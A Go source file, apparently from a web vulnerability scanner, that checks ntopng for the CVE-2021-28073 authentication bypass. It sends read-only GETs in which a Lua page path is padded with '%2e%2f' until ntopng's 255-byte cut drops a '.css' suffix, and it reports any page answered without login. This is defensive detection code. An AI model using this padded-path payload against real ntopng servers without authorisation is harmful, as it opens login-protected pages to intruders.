package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Ntopng{}) }

const ruleNtopngBypass = "app.ntopng.cve-2021-28073" //nolint:gosec // a rule ID, not a credential

// ntopngPage is the Lua page asked for: read-only, and behind the login.
const ntopngPage = "as_stats.lua"

// Ntopng checks ntopng for CVE-2021-28073 (4.2 and earlier): a request
// for a static file (.css) skips the login check, but ntopng cuts the
// path it opens at 255 bytes, so a path padded with ./ until the cut
// falls just before ".css" runs the Lua page in front of it, for anyone
// (and opens any Lua file, CVE-2021-28074's file inclusion).
//
// On ntopng (/ redirects to /lua/login.lua), it asks /lua/as_stats.lua
// (the control: the login) and then /lua/<./ n times>as_stats.lua.css
// for n from 90 to 120 (the padding depends on where ntopng is installed;
// vulhub's PoC's range): the Autonomous Systems page answered, without the
// login, is the finding. At most 31 GETs of a read-only page.
type Ntopng struct{}

func (Ntopng) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.ntopng",
		Name: "ntopng authentication bypass (CVE-2021-28073)",
		Description: "On ntopng, asks a Lua page behind the login as a .css file, padded with ./ until ntopng's 255-byte " +
			"path limit cuts the .css off: the page answered without the login means anyone reaches every page. Read-only GETs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "ntopng", "auth"},
		Rules:         []string{ruleNtopngBypass},
	}
}

// ntopngLogin reports whether ex is a redirect to ntopng's login.
func ntopngLogin(ex *httpx.Exchange) bool {
	return ex.Response.StatusCode >= 300 && ex.Response.StatusCode < 400 &&
		strings.Contains(ex.Response.Header.Get("Location"), "/lua/login.lua")
}

func (Ntopng) Run(ctx context.Context, env *engine.Env) error {
	root, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/"}).String())
	if err != nil || !ntopngLogin(root) {
		return nil
	}
	ctl, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/lua/" + ntopngPage}).String())
	if err != nil || !ntopngLogin(ctl) {
		return nil
	}
	for n := 90; n <= 120; n++ {
		if err := ctx.Err(); err != nil {
			return err
		}
		raw := "/lua/" + strings.Repeat("%2e%2f", n) + ntopngPage + ".css"
		req, err := rawRequest(ctx, env, http.MethodGet, raw, "")
		if err != nil {
			return nil
		}
		ex, err := env.HTTP.Do(req)
		// A page of ntopng's ("ntopng - Autonomous Systems"), not its login
		// ("Welcome to ntopng").
		if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("<title>ntopng")) {
			continue
		}
		u := env.Target.ResolveReference(&url.URL{Path: "/"}).String() + strings.TrimPrefix(raw, "/")
		ev := ex.Evidence()
		ev.Payload = raw
		ev.Highlight = "<title>ntopng"
		ev.Related = append(ev.Related, ctl.Exchange("The page asked plainly: the login"))
		ev.Data = map[string]string{"padding": strconv.Itoa(n),
			"shown": "/lua/" + ntopngPage + ", which sends anyone not signed in to the login, answered as a .css file padded " +
				"with ./ " + strconv.Itoa(n) + " times (ntopng cut the path at 255 bytes, dropping the .css)"}
		env.Emit(finding.Finding{RuleID: ruleNtopngBypass, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u, Method: http.MethodGet}, Evidence: ev})
		return nil
	}
	return nil
}
